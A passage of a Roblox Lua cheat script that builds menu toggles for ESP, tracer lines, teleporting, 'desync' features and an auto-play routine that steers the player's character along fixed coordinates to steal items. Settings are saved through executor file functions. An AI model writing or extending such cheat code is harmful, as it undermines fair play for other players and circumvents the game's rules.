    clk.BackgroundTransparency = 1
    clk.Text = ""
    clk.ZIndex = 7
    clk.Active = true
    clk.Activated:Connect(function()
        isOn = not isOn
        setKorbloxToggle(isOn)
        toggleKorblox(isOn)
        task.defer(function() if saveConfig then pcall(saveConfig, true) end end)
    end)
    setKorbloxToggle(State.korbloxEnabled)
    gap("Mechanics",2)
    div("Mechanics")
    gap("Mechanics",2)
end

-- ============================================================
-- ANIMATION PACK UI (fixed – now updates reliably)
-- ============================================================
do
    local row = mkRow("Mechanics", ROW_H)
    mkLbl(row, "Anim Pack", 8, 0, 0.35, ROW_H, 10, C.white, Enum.Font.GothamBold)

    local packLeft = Instance.new("TextButton", row)
    packLeft.Size = UDim2.new(0, 30, 0, 20)
    packLeft.Position = UDim2.new(0.55, 0, 0.5, -10)
    packLeft.BackgroundColor3 = C.ink
    packLeft.BorderSizePixel = 0
    packLeft.Text = "<"
    packLeft.TextColor3 = C.white
    packLeft.Font = Enum.Font.GothamBold
    packLeft.TextSize = 14
    Instance.new("UICorner", packLeft).CornerRadius = UDim.new(0, 5)
    local packStrokeL = Instance.new("UIStroke", packLeft); packStrokeL.Color = C.border; packStrokeL.Thickness = 1

    local packVal = Instance.new("TextLabel", row)
    packVal.Size = UDim2.new(0, 80, 0, 20)
    packVal.Position = UDim2.new(0.62, 0, 0.5, -10)
    packVal.BackgroundTransparency = 1
    packVal.Text = selectedAnimationPack or "OFF"
    packVal.TextColor3 = C.white
    packVal.Font = Enum.Font.GothamBold
    packVal.TextSize = 10
    packVal.TextXAlignment = Enum.TextXAlignment.Center

    local packRight = Instance.new("TextButton", row)
    packRight.Size = UDim2.new(0, 30, 0, 20)
    packRight.Position = UDim2.new(1, -34, 0.5, -10)
    packRight.BackgroundColor3 = C.ink
    packRight.BorderSizePixel = 0
    packRight.Text = ">"
    packRight.TextColor3 = C.white
    packRight.Font = Enum.Font.GothamBold
    packRight.TextSize = 14
    Instance.new("UICorner", packRight).CornerRadius = UDim.new(0, 5)
    local packStrokeR = Instance.new("UIStroke", packRight); packStrokeR.Color = C.border; packStrokeR.Thickness = 1

    local function updatePackDisplay()
        packVal.Text = selectedAnimationPack or "OFF"
    end

    local function changePack(delta)
        local idx = AnimationPackIndex + delta
        if idx < 1 then idx = #AnimationPackList end
        if idx > #AnimationPackList then idx = 1 end
        AnimationPackIndex = idx
        selectedAnimationPack = AnimationPackList[idx]
        _K7SaveAnimPackFile(selectedAnimationPack)
        applyAnimationPack(selectedAnimationPack)
        updatePackDisplay()
        task.defer(function() if saveConfig then pcall(saveConfig, true) end end)
        if delta > 0 then
            packRight.BackgroundColor3 = C.pink
            task.delay(0.1, function() if packRight and packRight.Parent then packRight.BackgroundColor3 = C.ink end end)
        else
            packLeft.BackgroundColor3 = C.pink
            task.delay(0.1, function() if packLeft and packLeft.Parent then packLeft.BackgroundColor3 = C.ink end end)
        end
    end

    packLeft.Activated:Connect(function() changePack(-1) end)
    packRight.Activated:Connect(function() changePack(1) end)

    syncAnimationPackIndex()
    updatePackDisplay()
end

gap("Mechanics",2); div("Mechanics"); gap("Mechanics",2)

sect("Movement","Teleport")
tpDownKeyBtn=mkKeybind("Movement","TP Down",Keys.tpDown,function(k) Keys.tpDown=k end)
setAutoTP=mkToggle("Movement","Auto TP Down",nil,State.autoTPEnabled,function(on)
	State.autoTPEnabled=on; if on then startAutoTP() else stopAutoTP() end
end)
UI.autoTPHeightBox=mkInput("Movement","Auto TP Height",State.autoTPHeight,function(v)
	local n=tonumber(v); if n and n>=0 and n<=500 then State.autoTPHeight=n end
end)
dropBrainrotKeyBtn=mkKeybind("Movement","Drop Brainrot",Keys.dropBrainrot,function(k) Keys.dropBrainrot=k end)

instaResetKeyBtn = mkKeybind("Movement","Insta Reset",Keys.instaReset,function(k) Keys.instaReset=k end)

-- ==== Auto Route (settings only, no separate UI) ====
do
	local KAP={enabled=false,mode="Half",leaveDelay=0.1,running=false,routeId=0,parts={},key=Enum.KeyCode.K}
	local routes={
		START_A={StartPoint=Vector3.new(-484.37,-5.22,94.32),Route={Vector3.new(-476,-8,29),Vector3.new(-480,-6,25),Vector3.new(-486,-6,25),Vector3.new(-475.75,-7.03,94.03)}},
		START_B={StartPoint=Vector3.new(-485.08,-5.22,25.94),Route={Vector3.new(-476.07,-8,91.05),Vector3.new(-480.07,-6,95.05),Vector3.new(-486.07,-6,95.05),Vector3.new(-476.08,-6.89,25.65)}},
	}
	local COLORS={Color3.fromRGB(70,255,120),Color3.fromRGB(255,70,70),Color3.fromRGB(255,160,40),Color3.fromRGB(255,230,60),Color3.fromRGB(60,220,255)}
	-- cached plot lookup (scanning the whole map every time caused FPS drops)
	local plotCache,plotCacheTime=nil,-1e9
	local function scanPlot()
		local plotPositions={[3]=Vector3.new(-476.75,10.46,7.11),[7]=Vector3.new(-476.75,10.46,114.11)}
		local plots=workspace:FindFirstChild("Plots")
		local list=plots and plots:GetDescendants() or workspace:GetDescendants()
		for _,obj in ipairs(list) do
			if obj.Name=="PlotSign" and obj:IsA("BasePart") then
				for plotNum,position in pairs(plotPositions) do
					if (obj.Position-position).Magnitude<5 then
						for _,label in ipairs(obj:GetDescendants()) do
							if label:IsA("TextLabel") and label.Text~="" and (string.find(label.Text,LP.Name,1,true) or string.find(label.Text,LP.DisplayName,1,true)) then
								return plotNum
							end
						end
					end
				end
			end
		end
	end
	local function getMyPlot()
		if os.clock()-plotCacheTime<10 then return plotCache end
		plotCache=scanPlot(); plotCacheTime=os.clock()
		return plotCache
	end
	KAP.offsets={A={},B={}}; KAP.colors={}; KAP.side="A"
	local PALETTE={
		{"White",Color3.fromRGB(255,255,255)},{"Red",Color3.fromRGB(255,70,70)},{"Orange",Color3.fromRGB(255,160,40)},
		{"Yellow",Color3.fromRGB(255,230,60)},{"Green",Color3.fromRGB(70,255,120)},{"Cyan",Color3.fromRGB(60,220,255)},
		{"Blue",Color3.fromRGB(60,120,255)},{"Purple",Color3.fromRGB(180,90,255)},{"Pink",Color3.fromRGB(255,100,200)},
	}
	local DEFAULT_COLOR={5,2,3,4,6}
	local function colorIndex(i) return KAP.colors[i] or DEFAULT_COLOR[i] or 1 end
	local function getRoute()
		local plot=getMyPlot(); local spawn
		if plot==3 then spawn=1 elseif plot==7 then spawn=2 else
			local root=LP.Character and LP.Character:FindFirstChild("HumanoidRootPart")
			if root then spawn=root.Position.Z<60 and 1 or 2 end
		end
		local base=spawn==1 and routes.START_B or spawn==2 and routes.START_A or nil
		if not base then return nil end
		KAP.side=spawn==1 and "B" or "A"
		local saved=KAP.offsets[KAP.side]
		local function pick(i,p) local o=saved[i]; return o and (p+Vector3.new(o[1],0,o[2])) or p end
		return {StartPoint=pick(1,base.StartPoint),Route={pick(2,base.Route[1]),pick(3,base.Route[2]),pick(4,base.Route[3]),pick(5,base.Route[4])}}
	end
	local function clearParts() for _,p in ipairs(KAP.parts) do if p and p.Parent then p:Destroy() end end; KAP.parts={} end
	local function drawRoute(r)
		clearParts()
		local folder=Instance.new("Folder"); folder.Name="AutoRouteESP"; folder.Parent=workspace; table.insert(KAP.parts,folder)
		for i,pos in ipairs({r.StartPoint,r.Route[1],r.Route[2],r.Route[3],r.Route[4]}) do
			local part=Instance.new("Part"); part.Shape=Enum.PartType.Ball; part.Size=Vector3.new(1.6,1.6,1.6)
			part.Anchored=true; part.CanCollide=false; part.CanTouch=false; part.CanQuery=false
			part.Transparency=0.65; part.Material=Enum.Material.Neon; part.Color=PALETTE[colorIndex(i)][2]; part.Position=pos; part.Parent=folder
			local bb=Instance.new("BillboardGui",part); bb.Size=UDim2.new(0,40,0,18); bb.StudsOffset=Vector3.new(0,1.8,0); bb.AlwaysOnTop=true
			local tl=Instance.new("TextLabel",bb); tl.Size=UDim2.fromScale(1,1); tl.BackgroundTransparency=1; tl.Text="P"..i; tl.TextColor3=part.Color; tl.TextStrokeTransparency=0.3; tl.Font=Enum.Font.GothamBold; tl.TextSize=12
		end
	end
	-- uses the hub's own speeds (burst-aware, same as the rest of the script)
	local function speedNormal() return State.burstActive and (tonumber(State.burstNormalSpeed) or tonumber(State.normalSpeed)) or tonumber(State.normalSpeed) or 60 end
	local function speedSteal() return State.burstActive and (tonumber(State.burstCarrySpeed) or tonumber(State.carrySpeed)) or tonumber(State.carrySpeed) or 30 end
	local function moveTo(point,spdFn,id)
		local root=LP.Character and LP.Character:FindFirstChild("HumanoidRootPart")
		if not root then return false end
		while KAP.running and id==KAP.routeId and State.instanceToken.alive do
			if not root.Parent then return false end
			local d=Vector3.new(point.X-root.Position.X,0,point.Z-root.Position.Z)
			if d.Magnitude<2 then break end
			d=d.Unit; local s=spdFn()
			root.AssemblyLinearVelocity=Vector3.new(d.X*s,root.AssemblyLinearVelocity.Y,d.Z*s)
			local hum=LP.Character and LP.Character:FindFirstChildOfClass("Humanoid")
			if hum then hum:Move(d,false) end
			RunService.Heartbeat:Wait()
		end
		if root.Parent then root.AssemblyLinearVelocity=Vector3.new(0,root.AssemblyLinearVelocity.Y,0) end
		return KAP.running and id==KAP.routeId
	end
	local function setBtnText()
		State.autoRouteRunning=KAP.running
		if KAP.refreshPanel then pcall(KAP.refreshPanel) end
		if mobBtnRefs and mobBtnRefs.autoRoute then pcall(mobBtnRefs.autoRoute,KAP.running) end
	end
	local function finish(id)
		if id and id~=KAP.routeId then return end
		KAP.running=false; clearParts()
		local hum=LP.Character and LP.Character:FindFirstChildOfClass("Humanoid")
		if hum then hum:Move(Vector3.zero,false) end
		setBtnText()
	end
	local function walk(r,id)
		if not moveTo(r.Route[1],speedNormal,id) then return finish(id) end
		if not moveTo(r.Route[2],speedNormal,id) then return finish(id) end
		if not moveTo(r.Route[3],speedNormal,id) then return finish(id) end
		if KAP.leaveDelay>0 then task.wait(KAP.leaveDelay) end
		if not KAP.running or id~=KAP.routeId then return finish(id) end
		if not moveTo(r.Route[2],speedSteal,id) then return finish(id) end
		if KAP.mode=="Half" then return finish(id) end
		if not moveTo(r.Route[1],speedSteal,id) then return finish(id) end
		if not moveTo(r.Route[4],speedSteal,id) then return finish(id) end
		if not moveTo(r.StartPoint,speedSteal,id) then return finish(id) end
		finish(id)
	end
	local function stop()
		KAP.routeId+=1; KAP.running=false; clearParts()
		local root=LP.Character and LP.Character:FindFirstChild("HumanoidRootPart")
		if root then root.AssemblyLinearVelocity=Vector3.new(0,root.AssemblyLinearVelocity.Y,0) end
		setBtnText()
	end
	local function start(force)
		if not KAP.enabled and not force then return end
		stop()
		local r=getRoute(); if not r then return end
		KAP.routeId+=1; local id=KAP.routeId; KAP.running=true; State.autoRouteRunning=true
		drawRoute(r); setBtnText()
		task.spawn(function() local ok=pcall(walk,r,id); if not ok then finish(id) end end)
	end
	local function toggleRun(force) if KAP.running then stop() else start(force) end end
	State.AutoRoute={toggle=function() toggleRun(true) end,isRunning=function() return KAP.running end}

	-- ==== Kawatan Auto Play floating window (black & gray) ====
	local T={bg=Color3.fromRGB(10,10,10),surface=Color3.fromRGB(45,45,45),accent=Color3.fromRGB(95,95,95),
		line=Color3.fromRGB(175,175,175),text=Color3.fromRGB(235,235,235),dim=Color3.fromRGB(150,150,150)}
	KAP.enabled=true
	local panel,statusLbl,playBtn,modeBtns,pointRows,delayBox
	local function mkB(parent,text,size,pos)
		local bt=Instance.new("TextButton"); bt.Size=size; bt.Position=pos; bt.BackgroundColor3=T.surface; bt.BorderSizePixel=0
		bt.TextColor3=T.text; bt.Font=Enum.Font.GothamBold; bt.TextSize=10; bt.Text=text; bt.AutoButtonColor=false; bt.Parent=parent
		Instance.new("UICorner",bt).CornerRadius=UDim.new(0,4); return bt
	end
	local function mkBox(parent,ph)
		local tb=Instance.new("TextBox"); tb.BackgroundColor3=T.surface; tb.BorderSizePixel=0; tb.TextColor3=T.text
		tb.PlaceholderText=ph; tb.PlaceholderColor3=T.dim; tb.Font=Enum.Font.GothamBold; tb.TextSize=11
		tb.ClearTextOnFocus=false; tb.Text=""; tb.Parent=parent
		Instance.new("UICorner",tb).CornerRadius=UDim.new(0,5); return tb
	end
	local function previewMarkers()
		if KAP.running then return end
		clearParts()
		if panel then local r=getRoute(); if r then drawRoute(r) end end
	end
	KAP.refreshPanel=function()
		if not panel then return end
		statusLbl.Text=(KAP.running and "Running" or "Idle").." | "..KAP.mode
		playBtn.Text=KAP.running and "STOP" or "PLAY"
		playBtn.BackgroundColor3=KAP.running and T.accent or T.surface
		for name,bt in pairs(modeBtns) do
			local on=KAP.mode==name; bt.BackgroundColor3=on and T.accent or T.surface; bt.TextColor3=on and T.text or T.dim
		end
		local saved=KAP.offsets[KAP.side]
		for i,pr in ipairs(pointRows) do
			local col=PALETTE[colorIndex(i)][2]; local o=saved[i] or {0,0}
			for a,tb in ipairs(pr) do
				tb.TextColor3=col
				if not tb:IsFocused() then tb.Text=tostring(math.floor(o[a]*100+0.5)/100) end
			end
		end
		if delayBox and not delayBox:IsFocused() then delayBox.Text=tostring(KAP.leaveDelay) end
		if not KAP.running then previewMarkers() end
	end
	local function closePanel()
		if panel then panel:Destroy() end
		panel,statusLbl,playBtn,modeBtns,pointRows,delayBox=nil,nil,nil,nil,nil,nil
		if not KAP.running then clearParts() end
	end
	local function openPanel()
		if panel then return end
		local pg=LP:WaitForChild("PlayerGui")
		local old=pg:FindFirstChild("RyukKawatanAutoPlay"); if old then old:Destroy() end
		local gui=Instance.new("ScreenGui"); gui.Name="RyukKawatanAutoPlay"; gui.ResetOnSpawn=false
		gui.DisplayOrder=999997; gui.ZIndexBehavior=Enum.ZIndexBehavior.Global; gui.Parent=pg; panel=gui
		local W,COLL,EXP=230,62,292
		local frame=Instance.new("Frame"); frame.Size=UDim2.new(0,W,0,KAP.collapsed and COLL or EXP)
		frame.Position=KAP.pos or UDim2.new(0.5,90,0.5,-46)
		frame.BackgroundColor3=T.bg; frame.BackgroundTransparency=0.05; frame.BorderSizePixel=0
		frame.Active=true; frame.Draggable=true; frame.ClipsDescendants=true; frame.Parent=gui
		Instance.new("UICorner",frame).CornerRadius=UDim.new(0,8)
		local st=Instance.new("UIStroke",frame); st.Color=T.line; st.Thickness=1.5; st.Transparency=0.3
		frame:GetPropertyChangedSignal("Position"):Connect(function() KAP.pos=frame.Position end)
		local coll=Instance.new("TextButton"); coll.Size=UDim2.new(0,20,0,22); coll.Position=UDim2.new(0,6,0,2)
		coll.BackgroundTransparency=1; coll.Text=KAP.collapsed and "▲" or "▼"; coll.TextColor3=T.line
		coll.TextSize=13; coll.Font=Enum.Font.GothamBold; coll.Parent=frame
		local title=Instance.new("TextLabel"); title.Size=UDim2.new(0,100,0,22); title.Position=UDim2.new(0,30,0,2)
		title.BackgroundTransparency=1; title.Text="Auto Play"; title.TextColor3=T.line; title.Font=Enum.Font.GothamBold
		title.TextSize=13; title.TextXAlignment=Enum.TextXAlignment.Left; title.Parent=frame
		local close=Instance.new("TextButton"); close.Size=UDim2.new(0,20,0,22); close.Position=UDim2.new(1,-24,0,2)
		close.BackgroundTransparency=1; close.Text="X"; close.TextColor3=T.dim; close.TextSize=12; close.Font=Enum.Font.GothamBold; close.Parent=frame
		close.MouseButton1Click:Connect(closePanel)
		statusLbl=Instance.new("TextLabel"); statusLbl.Size=UDim2.new(1,-60,0,22); statusLbl.Position=UDim2.new(0,30,0,2)
		statusLbl.BackgroundTransparency=1; statusLbl.TextColor3=T.dim; statusLbl.Font=Enum.Font.Gotham; statusLbl.TextSize=9
		statusLbl.TextXAlignment=Enum.TextXAlignment.Right; statusLbl.Parent=frame
		local content=Instance.new("Frame"); content.Size=UDim2.fromScale(1,1); content.BackgroundTransparency=1
		content.Visible=not KAP.collapsed; content.Parent=frame
		coll.MouseButton1Click:Connect(function()
			KAP.collapsed=not KAP.collapsed; coll.Text=KAP.collapsed and "▲" or "▼"; content.Visible=not KAP.collapsed
			game:GetService("TweenService"):Create(frame,TweenInfo.new(0.25,Enum.EasingStyle.Quad,Enum.EasingDirection.Out),{Size=UDim2.new(0,W,0,KAP.collapsed and COLL or EXP)}):Play()
		end)
		playBtn=mkB(frame,"PLAY",UDim2.new(1,-14,0,30),UDim2.new(0,7,0,26)); playBtn.TextSize=13
		playBtn.MouseButton1Click:Connect(function() toggleRun(true) end)
		local half=mkB(content,"HALF",UDim2.new(0.5,-9,0,20),UDim2.new(0,7,0,62))
		local full=mkB(content,"FULL",UDim2.new(0.5,-9,0,20),UDim2.new(0.5,2,0,62))
		modeBtns={Half=half,Full=full}
		half.MouseButton1Click:Connect(function() KAP.mode="Half"; KAP.refreshPanel() end)
		full.MouseButton1Click:Connect(function() KAP.mode="Full"; KAP.refreshPanel() end)
		pointRows={}
		for idx=1,5 do
			local y=88+(idx-1)*28
			local lbl=Instance.new("TextButton"); lbl.Size=UDim2.new(0,62,0,24); lbl.Position=UDim2.new(0,7,0,y)
			lbl.BackgroundTransparency=1; lbl.AutoButtonColor=false; lbl.Text="Point "..idx..":"; lbl.TextColor3=T.text
			lbl.Font=Enum.Font.Gotham; lbl.TextSize=11; lbl.TextXAlignment=Enum.TextXAlignment.Left; lbl.Parent=content
			lbl.MouseButton1Click:Connect(function() KAP.colors[idx]=colorIndex(idx)%#PALETTE+1; KAP.refreshPanel() end)
			local holder=Instance.new("Frame"); holder.Size=UDim2.new(1,-76,0,24); holder.Position=UDim2.new(0,69,0,y)
			holder.BackgroundTransparency=1; holder.Parent=content
			local boxes={}
			for a,axis in ipairs({"X","Z"}) do
				local tb=mkBox(holder,axis); tb.Size=UDim2.new(0.5,-3,1,0); tb.Position=UDim2.new((a-1)/2,1,0,0); boxes[a]=tb
				tb.FocusLost:Connect(function()
					local n=tonumber(tb.Text)
					if n then
						getRoute()
						local saved=KAP.offsets[KAP.side]; local o=saved[idx] or {0,0}
						o[a]=math.clamp(n,-50,50); saved[idx]=o
					end
					KAP.refreshPanel()
				end)
			end
			pointRows[idx]=boxes
		end
		local dy=88+5*28+4
		local dl=Instance.new("TextLabel"); dl.Size=UDim2.new(0,70,0,24); dl.Position=UDim2.new(0,7,0,dy)
		dl.BackgroundTransparency=1; dl.Text="Delay (s):"; dl.TextColor3=T.text; dl.Font=Enum.Font.Gotham; dl.TextSize=11
		dl.TextXAlignment=Enum.TextXAlignment.Left; dl.Parent=content
		delayBox=mkBox(content,"0.1"); delayBox.Size=UDim2.new(0,90,0,24); delayBox.Position=UDim2.new(0.5,-20,0,dy)
		delayBox.FocusLost:Connect(function()
			local n=tonumber(delayBox.Text); if n and n>=0 and n<=10 then KAP.leaveDelay=n end
			KAP.refreshPanel()
		end)
		local ky=dy+28
		local kl=Instance.new("TextLabel"); kl.Size=UDim2.new(0,70,0,24); kl.Position=UDim2.new(0,7,0,ky)
		kl.BackgroundTransparency=1; kl.Text="Key:"; kl.TextColor3=T.text; kl.Font=Enum.Font.Gotham; kl.TextSize=11
		kl.TextXAlignment=Enum.TextXAlignment.Left; kl.Parent=content
		local function keyName() return (KAP.key and KAP.key~=Enum.KeyCode.Unknown) and KAP.key.Name or "None" end
		local keyBtn=mkB(content,keyName(),UDim2.new(0,90,0,24),UDim2.new(0.5,-20,0,ky)); keyBtn.TextSize=11
		keyBtn.MouseButton1Click:Connect(function()
			if KAP.listening then return end
			KAP.listening=true; keyBtn.Text="..."; keyBtn.BackgroundColor3=T.accent
			local conn; conn=UIS.InputBegan:Connect(function(inp)
				if inp.UserInputType~=Enum.UserInputType.Keyboard then return end
				conn:Disconnect()
				if inp.KeyCode==Enum.KeyCode.Escape or inp.KeyCode==Enum.KeyCode.Backspace then KAP.key=Enum.KeyCode.Unknown else KAP.key=inp.KeyCode end
				if keyBtn.Parent then keyBtn.Text=keyName(); keyBtn.BackgroundColor3=T.surface end
				task.defer(function() KAP.listening=false end)
			end)
		end)
		task.spawn(function() getRoute(); KAP.refreshPanel() end)
	end

	sect("Movement","Auto Play")
	mkBtn("Movement","Auto Play Open",function() if panel then closePanel() else openPanel() end end)

	local c1=UIS.InputBegan:Connect(function(i,gp)
		if gp or not panel or KAP.listening then return end
		if KAP.key and KAP.key~=Enum.KeyCode.Unknown and i.KeyCode==KAP.key then toggleRun() end
	end)
	local c2=LP.CharacterAdded:Connect(function() if KAP.running then stop() end end)
	if State.trackConnection then State.trackConnection(c1); State.trackConnection(c2) end
	local prevCleanup=State.instanceToken.cleanup
	State.instanceToken.cleanup=function() stop(); c1:Disconnect(); c2:Disconnect(); if prevCleanup then prevCleanup() end end
	-- ==== AUTO PLAY PANEL PERSISTENCE (auto-saves every change) ====
	local KAP_FILE="RyukAutoPlaySettings.json"
	local HS_KAP=game:GetService("HttpService")
	local function kapSnapshot()
		local pos=KAP.pos
		return {
			mode=KAP.mode, leaveDelay=KAP.leaveDelay,
			key=(KAP.key and KAP.key.Name) or "Unknown",
			offsets=KAP.offsets, colors=KAP.colors, collapsed=KAP.collapsed==true,
			pos=pos and {pos.X.Scale,pos.X.Offset,pos.Y.Scale,pos.Y.Offset} or nil,
		}
	end
	local function kapSave()
		if not writefile then return end
		pcall(function() writefile(KAP_FILE,HS_KAP:JSONEncode(kapSnapshot())) end)
	end
	local function kapLoad()
		if not readfile then return end
		local ok,cfg=pcall(function()
			if isfile and not isfile(KAP_FILE) then return nil end
			return HS_KAP:JSONDecode(readfile(KAP_FILE))
		end)
		if not ok or type(cfg)~="table" then return end
		if cfg.mode=="Half" or cfg.mode=="Full" or cfg.mode=="Semi" then KAP.mode=cfg.mode end
		if type(cfg.leaveDelay)=="number" then KAP.leaveDelay=math.clamp(cfg.leaveDelay,0,10) end
		if type(cfg.key)=="string" and Enum.KeyCode[cfg.key] then KAP.key=Enum.KeyCode[cfg.key] end
		if type(cfg.offsets)=="table" then
			for _,side in ipairs({"A","B"}) do
				local src=cfg.offsets[side]
				if type(src)=="table" then
					KAP.offsets[side]={}
					for k,o in pairs(src) do
						local i=tonumber(k)
						if i and type(o)=="table" and type(o[1])=="number" and type(o[2])=="number" then
							KAP.offsets[side][i]={o[1],o[2]}
						end
					end
				end
			end
		end
		if type(cfg.colors)=="table" then
			KAP.colors={}
			for k,v in pairs(cfg.colors) do local i=tonumber(k); if i and type(v)=="number" then KAP.colors[i]=v end end
		end
		if cfg.collapsed~=nil then KAP.collapsed=cfg.collapsed==true end
		if type(cfg.pos)=="table" and #cfg.pos==4 then KAP.pos=UDim2.new(cfg.pos[1],cfg.pos[2],cfg.pos[3],cfg.pos[4]) end
	end
	kapLoad()
	local origRefresh=KAP.refreshPanel
	KAP.refreshPanel=function(...)
		if origRefresh then origRefresh(...) end
		task.defer(kapSave)
	end
	task.spawn(function()
		local last=""
		pcall(function() last=HS_KAP:JSONEncode(kapSnapshot()) end)
		while State.instanceToken do
			task.wait(0.5)
			local ok,cur=pcall(function() return HS_KAP:JSONEncode(kapSnapshot()) end)
			if ok and cur~=last then last=cur; kapSave() end
		end
	end)
	gap("Movement",2); div("Movement"); gap("Movement",2)
end

gap("Movement",2); div("Movement"); gap("Movement",2)

sect("_Hidden","Desync Bat")
setDesyncBat,State.desyncBatKeyBtn=mkToggle("_Hidden","Desync Bat",Keys.desyncBat,false,
	function(on) setDesyncBatEnabled(on) end,function(k) Keys.desyncBat=k end)
local function addDesyncModeButton(text, position, mode)
	local button=Instance.new("TextButton",State.desyncBatKeyBtn.Parent)
	button.Size=UDim2.new(0,22,0,18); button.Position=UDim2.new(1,position,0.5,-9)
	button.BackgroundColor3=State.desyncBatMode==mode and C.on or C.ink; button.BorderSizePixel=0; button.Text=text
	button.TextColor3=C.white; button.Font=Enum.Font.GothamBold; button.TextSize=8; button.ZIndex=6
	Instance.new("UICorner",button).CornerRadius=UDim.new(0,4)
	local stroke=Instance.new("UIStroke",button); stroke.Color=C.border; stroke.Thickness=1
	button.Activated:Connect(function()
		if State.desyncBatMode==mode then return end
		local wasEnabled=State.desyncBatToggled
		if wasEnabled then setDesyncBatEnabled(false) end
		State.desyncBatMode=mode
		button.BackgroundColor3=C.on
		for _, sibling in ipairs(button.Parent:GetChildren()) do
			if sibling.Name=="DesyncModeButton" and sibling~=button then sibling.BackgroundColor3=C.ink end
		end
		if wasEnabled then setDesyncBatEnabled(true) end
	end)
	button.Name="DesyncModeButton"
end
addDesyncModeButton("V1",-154,"V1")
addDesyncModeButton("V2",-128,"V2")
gap("_Hidden",2); div("_Hidden"); gap("_Hidden",2)

sect("_Hidden","Desync Protection")
setAntiDesync,antiDesyncKeyBtn=mkToggle("_Hidden","Desync Protection",Keys.antiDesync,false,
	function(on) State.antiDesyncToggled=on; if on then startAntiDesync() else stopAntiDesync() end end,function(k) Keys.antiDesync=k end)
gap("_Hidden",2); div("_Hidden"); gap("_Hidden",2)

sect("_Hidden","Auto Play")
setAutoPlay,autoPlayKeyBtn=mkToggle("_Hidden","Open Auto Play",Keys.autoPlay,false,
	function(on) State.autoPlayEnabled=on; if on then startAutoPlay() else stopAutoPlay() end end,function(k) Keys.autoPlay=k end)
gap("_Hidden",2); div("_Hidden"); gap("_Hidden",2)

sect("Settings","Interface")
guiHideKeyBtn=mkKeybind("Settings","Hide GUI",Keys.guiHide,function(k) Keys.guiHide=k end)
setMobButtons=mkToggle("Settings","Mobile Buttons",nil,State.mobileButtonsEnabled,function(on)
	State.mobileButtonsEnabled=on
	if on then buildMobileButtons() else destroyMobileButtons() end
end)
mkInput("Settings","Btn Size",State.mobileButtonsSize,function(v)
	local n=tonumber(v)
	if n and n>=40 and n<=150 then
		State.mobileButtonsSize=math.floor(n)
		if State.mobileButtonsEnabled then buildMobileButtons() end
	end
end)
mkBtn("Settings","Reset Button Positions",function()
	pcall(function() if writefile then writefile(MOB_POS_FILE,"{}") end end)
	if State.mobileButtonsEnabled then buildMobileButtons() end
end)
setCircleButtons=mkToggle("Settings","Circle Buttons",nil,State.circleButtonsEnabled,function(on)
	State.circleButtonsEnabled=on
	if State.mobileButtonsEnabled then buildMobileButtons() end
end)
setPerButtonDrag=mkToggle("Settings","Btn Drag Per Btn",nil,State.perButtonDragEnabled,function(on)
	State.perButtonDragEnabled=on
	if State.mobileButtonsEnabled then buildMobileButtons() end
end)
State.setButtonLock=mkToggle("Settings","Lock Button Positions",nil,State.mobileButtonsLocked,function(on)
	State.mobileButtonsLocked=on
	if State.mobileButtonsEnabled then buildMobileButtons() end
end)
setShowFlyButton = mkToggle("_Hidden","Show Fly Button",nil,State.showFlyButton,function(on)
	State.showFlyButton = on
	buildMobileButtons()
end)
setShowDesyncButton = mkToggle("_Hidden","Show Desync Protection Button",nil,State.showDesyncButton,function(on)
	State.showDesyncButton = on
	buildMobileButtons()
end)
mkStatus("Settings","Remove Keybind","DEL / TAP 2X")
gap("Settings",4); div("Settings"); gap("Settings",4)
sect("Settings","Controller Binds")
mkStatus("Settings","Change Bind","SELECT + PRESS PAD")
for _,def in ipairs(State.Controller.defs) do
	mkControllerBind("Settings",def.label,def.action)
end
gap("Settings",4); div("Settings"); gap("Settings",4)
sect("Settings","Visuals")
setEsp=mkToggle("Settings","ESP",nil,State.espEnabled,function(on)
	State.espEnabled=on; if on then startEsp() else stopEsp() end
end)
setTracer=mkToggle("Settings","Tracer Lines",nil,State.tracerEnabled,function(on)
	State.tracerEnabled=on; if on then startTracer() else stopTracer() end
end)
do
	local stretchVisual
	stretchVisual = mkToggle("Performance","Stretch Rez",nil,State.stretchRezEnabled,function(on)
		setStretchRez(on)
	end)
	local applyStretch = setStretchRez
	setStretchRez = function(on)
		if stretchVisual then stretchVisual(on) end
		applyStretch(on)
	end
end
;(function()
	gap("Performance",2); div("Performance"); gap("Performance",2)
	sect("Performance","FOV")
	local row=mkRow("Performance",ROW_H)
	mkLbl(row,"Stretch FOV",8,0,0.38,ROW_H,10,C.white,Enum.Font.GothamBold)
	local btnFrame=Instance.new("Frame",row)
	btnFrame.Size=UDim2.new(0,138,0,22); btnFrame.Position=UDim2.new(1,-142,0.5,-11)
	btnFrame.BackgroundTransparency=1; btnFrame.BorderSizePixel=0
	State.stretchFovBtns={}
	State.refreshStretchFovButtons=function()
		for value,button in pairs(State.stretchFovBtns) do
			local active=value==State.stretchFOV
			tw(button,0.12,{BackgroundColor3=active and C.pink or C.ink,TextColor3=active and C.white or C.dim})
		end
	end
	for index,value in ipairs({90,120,180}) do
		local button=Instance.new("TextButton",btnFrame)
		button.Size=UDim2.fromOffset(42,22); button.Position=UDim2.fromOffset((index-1)*48,0)
		button.BackgroundColor3=C.ink; button.BorderSizePixel=0; button.Text=tostring(value)
		button.TextColor3=C.dim; button.Font=Enum.Font.GothamBold; button.TextSize=9
		Instance.new("UICorner",button).CornerRadius=UDim.new(0,5)
		local stroke=Instance.new("UIStroke",button); stroke.Color=C.border; stroke.Thickness=1
		State.stretchFovBtns[value]=button
		button.Activated:Connect(function()
			State.stretchFOV=value
			if State.stretchRezEnabled then State.applyStretchFOV(value) end
			State.refreshStretchFovButtons()
			task.defer(function() if saveConfig then pcall(saveConfig,true) end end)
		end)
	end
	State.refreshStretchFovButtons()
	State.normalFOVBox=mkInput("Performance","FOV (normal)",State.normalFOV,function(v)
		local value=tonumber(v)
		if value and value>=70 and value<=180 then
			State.normalFOV=value
			if not State.stretchRezEnabled then State.applyStretchFOV(value) end
			task.defer(function() if saveConfig then pcall(saveConfig,true) end end)
		elseif State.normalFOVBox then State.normalFOVBox.Text=tostring(State.normalFOV) end
	end)
end)()
do
	local darkVisual
	darkVisual = mkToggle("Settings","Dark Mode",nil,State.darkModeEnabled,function(on)
		setDarkMode(on)
	end)
	local applyDark = setDarkMode
	setDarkMode = function(on)
		if darkVisual then darkVisual(on) end
		applyDark(on)
	end
end
do
	local ultraVisual
	ultraVisual = mkToggle("Performance","Ultra Mode",nil,State.ultraModeEnabled,function(on)
		setUltraMode(on)
	end)
	setUltraMode = function(on)
		State.ultraModeEnabled=on
